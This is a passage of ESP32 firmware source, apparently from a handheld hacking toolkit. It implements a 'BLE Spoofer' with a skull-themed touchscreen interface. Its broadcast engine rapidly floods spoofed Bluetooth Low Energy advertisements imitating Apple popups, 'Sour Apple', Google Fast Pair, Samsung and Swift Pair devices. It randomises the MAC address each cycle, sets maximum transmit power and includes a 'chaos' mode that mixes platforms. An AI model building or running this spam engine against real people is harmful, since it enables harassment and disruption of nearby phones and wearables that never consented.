            tft.drawFastHLine(x + 1, barY + barH - 1 - y, barWidth - 2, color);
        }

        // Glow at base for hot bars
        if (heat > 80) {
            tft.drawFastHLine(x + 1, barY + barH, barWidth - 2, HALEHOUND_HOTPINK);
        }
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// SKULL ROWS — 2x8 with animated wave + red pulse on active broadcast
// ═══════════════════════════════════════════════════════════════════════════

static void drawSkulls() {
    int skullStartX = 10;
    int skullSpacing = (SCREEN_WIDTH - 20) / SP_SKULL_NUM;

    for (int row = 0; row < SP_SKULL_ROWS; row++) {
        int rowY = SP_SKULL_Y + (row * SP_SKULL_ROW_SPACING);

        for (int i = 0; i < SP_SKULL_NUM; i++) {
            int x = skullStartX + (i * skullSpacing);
            tft.fillRect(x, rowY, 16, 16, TFT_BLACK);

            uint16_t color;
            if (spamming) {
                // Map current mode to a "hot skull" position for visual feedback
                int activeSkull = currentMode % SP_SKULL_NUM;
                int dist = abs(i - activeSkull);

                if (dist == 0) {
                    // ACTIVE MODE SKULL — pulsing bright red
                    int pulse = (skullFrame + (row * 2)) % 4;
                    uint8_t brightness = 180 + (pulse * 25);
                    color = tft.color565(brightness, 0, 0);
                } else if (dist == 1) {
                    // ADJACENT SKULLS — orange glow
                    int pulse = (skullFrame + i + (row * 3)) % 6;
                    uint8_t r = 200 + (pulse * 9);
                    uint8_t g = 40 + (pulse * 8);
                    color = tft.color565(r, g, 0);
                } else {
                    // Normal cyan-to-hot-pink wave
                    int phase = (skullFrame + i + (row * 3)) % 8;
                    if (phase < 4) {
                        float ratio = phase / 3.0f;
                        color = spGradientColor(ratio);
                    } else {
                        float ratio = (phase - 4) / 3.0f;
                        uint8_t r = 255 - (uint8_t)(ratio * 255);
                        uint8_t g = 28 + (uint8_t)(ratio * (207 - 28));
                        uint8_t b = 82 + (uint8_t)(ratio * (255 - 82));
                        color = tft.color565(r, g, b);
                    }
                }
            } else {
                color = HALEHOUND_GUNMETAL;  // Gray when inactive
            }

            tft.drawBitmap(x, rowY, spSkulls[i], 16, 16, color);
        }

        // TX/OFF label next to first row
        if (row == 0) {
            tft.fillRect(skullStartX + (SP_SKULL_NUM * skullSpacing), rowY, 50, 16, TFT_BLACK);
            tft.setTextColor(spamming ? HALEHOUND_HOTPINK : HALEHOUND_GUNMETAL, TFT_BLACK);
            tft.setTextSize(1);
            tft.setCursor(skullStartX + (SP_SKULL_NUM * skullSpacing) + 5, rowY + 4);
            tft.print(spamming ? "TX!" : "OFF");
        }
    }

    skullFrame++;
}

// ═══════════════════════════════════════════════════════════════════════════
// COUNTER BAR — Gradient progress bar + rate display
// ═══════════════════════════════════════════════════════════════════════════

static void drawCounter() {
    int counterY = SCREEN_HEIGHT - 30;
    tft.fillRect(0, counterY, SCREEN_WIDTH, 25, TFT_BLACK);

    // Gradient bar showing activity (fills based on rate, max at 30/s)
    int barX = 10;
    int barY = counterY + 2;
    int barW = SCALE_W(140);
    int barH = 10;

    // Border
    tft.drawRoundRect(barX - 1, barY - 1, barW + 2, barH + 2, 2, HALEHOUND_MAGENTA);
    tft.fillRoundRect(barX, barY, barW, barH, 1, HALEHOUND_DARK);

    // Fill with gradient based on rate (0-30 pps mapped to 0-100%)
    float fillPct = (currentRate > 0) ? (float)currentRate / 30.0f : 0.0f;
    if (fillPct > 1.0f) fillPct = 1.0f;
    int fillW = (int)(fillPct * barW);
    if (fillW > 0) {
        for (int px = 0; px < fillW; px++) {
            float ratio = (float)px / (float)barW;
            uint16_t c = spGradientColor(ratio);
            tft.drawFastVLine(barX + px, barY + 1, barH - 2, c);
        }
    }

    // Packet count inside the bar
    tft.setTextSize(1);
    tft.setTextColor(HALEHOUND_BRIGHT, TFT_BLACK);
    char cntBuf[12];
    snprintf(cntBuf, sizeof(cntBuf), "%lu", packetCount);
    tft.setCursor(barX + 4, barY + 1);
    tft.print(cntBuf);

    // Rate display to the right
    tft.setTextColor(spamming ? HALEHOUND_HOTPINK : HALEHOUND_GUNMETAL, TFT_BLACK);
    tft.setCursor(SCALE_X(160), counterY + 3);
    tft.printf("%d pkt/s", currentRate);

    // Small skull icon next to rate when active
    if (spamming) {
        tft.drawBitmap(SCALE_X(220), counterY + 1, bitmap_icon_skull_bluetooth, 16, 16, HALEHOUND_HOTPINK);
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// MODE / DEVICE CONTROL
// ═══════════════════════════════════════════════════════════════════════════

static void nextMode() {
    currentMode = (currentMode + 1) % MODE_COUNT;
    drawHeader();
    char buf[42];
    snprintf(buf, sizeof(buf), "[*] Mode: %s", MODE_NAMES[currentMode]);
    addLogEntry(buf, HALEHOUND_HOTPINK);
}

static void prevMode() {
    currentMode = (currentMode - 1 + MODE_COUNT) % MODE_COUNT;
    drawHeader();
    char buf[42];
    snprintf(buf, sizeof(buf), "[*] Mode: %s", MODE_NAMES[currentMode]);
    addLogEntry(buf, HALEHOUND_HOTPINK);
}

static void nextDevice() {
    if (currentMode == MODE_CHAOS) return;
    int count = getDeviceCount(currentMode);
    if (count == 0) return;
    deviceIndex[currentMode] = (deviceIndex[currentMode] + 1) % count;
    drawHeader();
}

static void prevDevice() {
    if (currentMode == MODE_CHAOS) return;
    int count = getDeviceCount(currentMode);
    if (count == 0) return;
    deviceIndex[currentMode] = (deviceIndex[currentMode] - 1 + count) % count;
    drawHeader();
}

// ═══════════════════════════════════════════════════════════════════════════
// RAW ESP-IDF ADVERTISING PARAMS (bypasses Arduino wrapper for reliable BLE spam)
// ADV_TYPE_NONCONN_IND = non-connectable undirected (BLE spam standard)
// BLE_ADDR_TYPE_RANDOM = use our random MAC per broadcast cycle
// 0x20 interval = 20ms = fastest BLE spec allows
// ═══════════════════════════════════════════════════════════════════════════

static esp_ble_adv_params_t bleSpamAdvParams = {
    .adv_int_min = 0x20,
    .adv_int_max = 0x20,
    .adv_type = ADV_TYPE_NONCONN_IND,
    .own_addr_type = BLE_ADDR_TYPE_RANDOM,
    .channel_map = ADV_CHNL_ALL,
    .adv_filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY,
};

// ═══════════════════════════════════════════════════════════════════════════
// BROADCAST ENGINE
// ═══════════════════════════════════════════════════════════════════════════

static void doBroadcast() {
    // ═══════════════════════════════════════════════════════════════════════
    // BLE BROADCAST — Raw ESP-IDF API (Arduino wrapper doesn't cycle MACs correctly)
    // Sequence: stop → setRandAddr → configDataRaw → start → delay → stop
    // ═══════════════════════════════════════════════════════════════════════

    // Stop any current advertising
    esp_ble_gap_stop_advertising();

    // Generate random BLE MAC address
    esp_bd_addr_t addr;
    esp_fill_random(addr, 6);
    addr[0] |= 0xC0;  // Set top 2 bits for BLE random static address type

    // Set random address via raw ESP-IDF (wrapper doesn't handle rapid cycling)
    esp_ble_gap_set_rand_addr(addr);

    // Determine what to broadcast
    int broadcastMode = currentMode;
    int broadcastIdx = 0;
    const char* deviceName = "";

    if (currentMode == MODE_CHAOS) {
        broadcastMode = chaosStep % (MODE_COUNT - 1);
        int count = getDeviceCount(broadcastMode);
        broadcastIdx = (count > 0) ? random(count) : 0;
        chaosStep++;
    } else {
        broadcastIdx = deviceIndex[currentMode];
    }

    // Build payload
    BLEAdvertisementData advData = BLEAdvertisementData();

    switch (broadcastMode) {
        case MODE_APPLE_POPUP:
            getApplePopupPayload(advData, broadcastIdx);
            deviceName = APPLE_NAMES[broadcastIdx % APPLE_COUNT];
            break;

        case MODE_SOUR_APPLE: {
            int randType = random(SOUR_APPLE_COUNT);
            getSourApplePayload(advData, randType);
            deviceName = SOUR_APPLE_NAMES[randType];
            break;
        }

        case MODE_FAST_PAIR:
            getFastPairPayload(advData, broadcastIdx);
            deviceName = FAST_PAIR_NAMES[broadcastIdx % FAST_PAIR_COUNT];
            break;

        case MODE_SAMSUNG_BUDS:
            getSamsungBudsPayload(advData, broadcastIdx);
            deviceName = SAMSUNG_BUDS_NAMES[broadcastIdx % SAMSUNG_BUDS_COUNT];
            break;

        case MODE_SAMSUNG_WATCH:
            getSamsungWatchPayload(advData, broadcastIdx);
            deviceName = SAMSUNG_WATCH_NAMES[broadcastIdx % SAMSUNG_WATCH_COUNT];
            break;

        case MODE_SWIFT_PAIR:
            getSwiftPairPayload(advData, broadcastIdx);
            deviceName = SWIFT_PAIR_NAMES[broadcastIdx % SWIFT_PAIR_COUNT];
            break;

        default:
            return;
    }

    // Set raw advertising data via ESP-IDF (bypasses Arduino wrapper for reliable cycling)
    std::string payload = advData.getPayload();
    esp_ble_gap_config_adv_data_raw((uint8_t*)payload.data(), payload.length());

    // Brief pause for data config to take effect
    delay(1);

    // Start advertising with raw ESP-IDF params (proven pattern from ESP32-BLE-Spam)
    esp_ble_gap_start_advertising(&bleSpamAdvParams);

    // Let BLE controller fire advertising events on channels 37/38/39
    // 20ms = at least one full advertising interval
    delay(20);

    // Stop advertising (clean cycle for next random MAC)
    esp_ble_gap_stop_advertising();

    // Update counters
    packetCount++;
    rateWindowCount++;

    // Log first 5 packets to serial for debugging
    if (packetCount <= 5) {
        Serial.printf("[BLESPOOF] TX #%lu mode=%d len=%d addr=%02X:%02X:%02X\n",
            packetCount, broadcastMode, (int)payload.length(), addr[0], addr[1], addr[2]);
    }

    // Log entry with truncated MAC (all stack-allocated, zero heap allocs)
    char logBuf[42];
    snprintf(logBuf, sizeof(logBuf), "[+] %s -> %02X:%02X:%02X", deviceName, addr[0], addr[1], addr[2]);
    addLogEntry(logBuf, HALEHOUND_VIOLET);
}

// ═══════════════════════════════════════════════════════════════════════════
// CORE 0 BROADCAST TASK — Runs doBroadcast() as fast as BLE allows
// BLE advertising has inherent ~21ms per cycle (delay(1) + delay(20))
// Removing the 40ms throttle roughly doubles broadcast rate (~45-50/sec)
// ═══════════════════════════════════════════════════════════════════════════

static void spamTxTask(void* param) {
    spamTaskRunning = true;
    unsigned long rateStart = millis();

    while (spamming) {
        // Heap safety — BLEAdvertisementData allocates std::string on heap
        if (esp_get_free_heap_size() < 8192) {
            vTaskDelay(pdMS_TO_TICKS(50));
            continue;
        }

        doBroadcast();  // Increments packetCount and rateWindowCount

        // Update rate counter every second
        unsigned long now = millis();
        if (now - rateStart >= 1000) {
            currentRate = (uint16_t)rateWindowCount;
            rateWindowCount = 0;
            rateStart = now;
        }

        // Yield — delay(20) in doBroadcast already yields, but belt and suspenders
        vTaskDelay(1);
    }

    spamTaskRunning = false;
    vTaskDelete(NULL);
}

static void startSpamTask() {
    if (spamTaskHandle != NULL) return;
    xTaskCreatePinnedToCore(spamTxTask, "bleSpam", 8192, NULL, 1, &spamTaskHandle, 0);
}

static void stopSpamTask() {
    spamming = false;
    if (spamTaskHandle == NULL) return;

    // Wait for task to finish (500ms timeout)
    unsigned long start = millis();
    while (spamTaskRunning && (millis() - start < 500)) {
        delay(10);
    }

    // Force kill if task didn't exit cleanly
    if (spamTaskRunning) {
        vTaskDelete(spamTaskHandle);
    }

    spamTaskHandle = NULL;
    spamTaskRunning = false;

    // Stop any lingering advertising
    esp_ble_gap_stop_advertising();
}

static void startSpam() {
    spamming = true;
    rateWindowCount = 0;
    addLogEntry("[!] SPAM STARTED", HALEHOUND_HOTPINK);
    drawIconBar();
    drawHeader();
    drawLog();  // Force immediate log display on state change

    startSpamTask();  // Launch Core 0 broadcast engine

    #if CYD_DEBUG
    Serial.printf("[BLESPOOF] Started - Mode: %s (Core 0)\n", MODE_NAMES[currentMode]);
    #endif
}

static void stopSpam() {
    stopSpamTask();  // Stop Core 0 task first
    addLogEntry("[!] SPAM STOPPED", HALEHOUND_HOTPINK);
    drawIconBar();
    drawHeader();

    #if CYD_DEBUG
    Serial.println("[BLESPOOF] Stopped");
    #endif
}

static void toggleSpam() {
    if (spamming) stopSpam(); else startSpam();
}

// ═══════════════════════════════════════════════════════════════════════════
// PUBLIC FUNCTIONS
// ═══════════════════════════════════════════════════════════════════════════

void setInitialMode(int mode) {
    initialMode = mode;
}

void setup() {
    if (initialized) return;

    #if CYD_DEBUG
    Serial.println("[BLESPOOF] Initializing Multi-Platform BLE Spoofer...");
    #endif

    tft.fillScreen(HALEHOUND_BLACK);
    drawStatusBar();

    // Kill WiFi completely — it shares the 2.4GHz radio with BLE
    // MUST use Arduino API to keep _esp_wifi_started flag in sync
    WiFi.mode(WIFI_OFF);
    delay(200);

    // Initialize BLE — must wait for controller to be fully ready before setting TX power
    releaseClassicBtMemory();
    BLEDevice::init("HailCat");
    delay(150);  // BLE controller needs time to finish internal init

    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_DEFAULT, ESP_PWR_LVL_P9);
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);

    Serial.println("[BLESPOOF] BLE stack initialized, max TX power set");

    // Reset state
    spamming = false;
    exitRequested = false;
    packetCount = 0;
    currentRate = 0;
    rateWindowCount = 0;
    logCount = 0;
    skullFrame = 0;
    chaosStep = 0;
    for (int i = 0; i < MODE_COUNT; i++) deviceIndex[i] = 0;
    spamTaskHandle = NULL;
    spamTaskRunning = false;

    // Apply initial mode if set (for SourApple redirect)
    if (initialMode >= 0 && initialMode < MODE_COUNT) {
        currentMode = initialMode;
        initialMode = -1;
    } else {
        currentMode = MODE_APPLE_POPUP;
    }

    // Draw full UI
    drawIconBar();
    drawHeader();
    drawEqualizer();
    drawSkulls();
    drawCounter();

    addLogEntry("[*] BLE Spoofer ready", HALEHOUND_MAGENTA);
    char modeBuf[42];
    snprintf(modeBuf, sizeof(modeBuf), "[*] Mode: %s", MODE_NAMES[currentMode]);
    addLogEntry(modeBuf, HALEHOUND_MAGENTA);
    drawLog();  // Force initial log display

    lastDisplayUpdate = millis();
    initialized = true;

    #if CYD_DEBUG
    Serial.println("[BLESPOOF] Ready");
    #endif
}

void loop() {
    if (!initialized) return;

    touchButtonsUpdate();

    // ═══════════════════════════════════════════════════════════════════════
    // TOUCH HANDLING - with release detection (prevents repeat triggers)
    // Icons: Back=10, Toggle=60, PrevMode=105, NextMode=140, PrevDev=180, NextDev=215
    // ═══════════════════════════════════════════════════════════════════════
    uint16_t tx, ty;
    if (getTouchPoint(&tx, &ty)) {
        // Icon bar area
        if (ty >= ICON_BAR_Y && ty <= (ICON_BAR_BOTTOM + 4)) {
            // Wait for touch release to prevent repeated triggers
            waitForTouchRelease();

            // Back icon (x=10)
            if (tx >= 5 && tx <= 30) {
                if (spamming) stopSpam();
                exitRequested = true;
                return;
            }
            // Toggle icon (x=60)
            else if (tx >= 50 && tx <= 80) {
                toggleSpam();
                return;
            }
            // Prev mode icon (x=105)
            else if (tx >= 95 && tx <= 125) {
                prevMode();
                return;
            }
            // Next mode icon (x=140)
            else if (tx >= 130 && tx <= 160) {
                nextMode();
                return;
            }
            // Prev device icon (x=180)
            else if (tx >= 170 && tx <= 200) {
                prevDevice();
                return;
            }
            // Next device icon at right edge
            else if (tx >= (tft.width() - 35) && tx <= tft.width()) {
                nextDevice();
                return;
            }
        }
    }

    // Hardware button fallback
    if (buttonPressed(BTN_BACK) || buttonPressed(BTN_BOOT)) {
        if (spamming) stopSpam();
        exitRequested = true;
        return;
    }

    // Button navigation
    if (buttonPressed(BTN_LEFT)) prevDevice();
    if (buttonPressed(BTN_RIGHT)) nextDevice();
    if (buttonPressed(BTN_UP)) prevMode();
    if (buttonPressed(BTN_DOWN)) nextMode();
    if (buttonPressed(BTN_SELECT)) toggleSpam();

    // Broadcast engine runs on Core 0 (spamTxTask)
    // Rate calculation also runs on Core 0

    // Feed the watchdog
    yield();

    // ═══════════════════════════════════════════════════════════════════════
    // DISPLAY UPDATE (~10fps = 100ms throttle for skulls + counter + log)
    // ═══════════════════════════════════════════════════════════════════════
    if (millis() - lastDisplayUpdate >= 100) {
        drawEqualizer();
        drawSkulls();
        drawCounter();
        drawLog();
        lastDisplayUpdate = millis();
    }
}

bool isExitRequested() {
    return exitRequested;
}

void cleanup() {
    stopSpamTask();  // Stop Core 0 task before BLE teardown

    BLEDevice::deinit(false);  // false = library bug: deinit(true) never resets initialized flag

    spamming = false;
    initialized = false;
    exitRequested = false;
    initialMode = -1;
    logDirty = false;
    logCount = 0;

    #if CYD_DEBUG
    Serial.println("[BLESPOOF] Cleanup complete");
    #endif
}

}  // namespace BleSpoofer
